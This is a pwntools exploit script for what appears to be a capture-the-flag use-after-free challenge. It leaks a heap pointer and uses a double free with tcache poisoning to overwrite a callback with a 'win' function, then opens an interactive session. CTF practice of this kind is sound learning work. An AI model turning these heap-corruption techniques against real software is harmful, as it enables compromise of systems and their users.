from pwn import*
p=process('../chals/07-uaf/chal')
elf=ELF('../chals/07-uaf/chal')
callback=elf.symbols['callback']
win=elf.symbols['win']
def add(idx,data):
    p.sendlineafter(b'6 show\n',b'1')
    p.sendlineafter(b'idx:',str(idx).encode())
    p.sendlineafter(b'content:',data)
def free(idx):
    p.sendlineafter(b'6 show\n',b'2')
    p.sendlineafter(b'idx:',str(idx).encode())
def edit(idx,data):
    p.sendlineafter(b'6 show\n',b'3')
    p.sendlineafter(b'idx:',str(idx).encode())
    p.sendlineafter(b'content:',data)
def show(idx):
    p.sendlineafter(b'6 show\n',b'6')
    p.sendlineafter(b'idx:',str(idx).encode())
    return p.recvuntil(b'1 add\n')[:-6]
def trigger():
    p.sendlineafter(b'6 show\n',b'4')
for i in range(9):
    add(i,b'aaa')
for i in range(7):
    free(i)
leak=show(0)
heap_shift=u64(leak.ljust(8,b'\x00'))
print(hex(heap_shift))
free(7)
free(8)
free(7)
for i in range(7):
    add(i,b'x')
add(7,b'x')
add(8,b'x')
add(9,b'x')
target=(callback-1) & ~0xf
free(7)
free(2)
edit(2,p64(target^heap_shift))
add(2,b'x')
add(3,b'A'*16+p64(win)[:3])
trigger()
p.interactive()
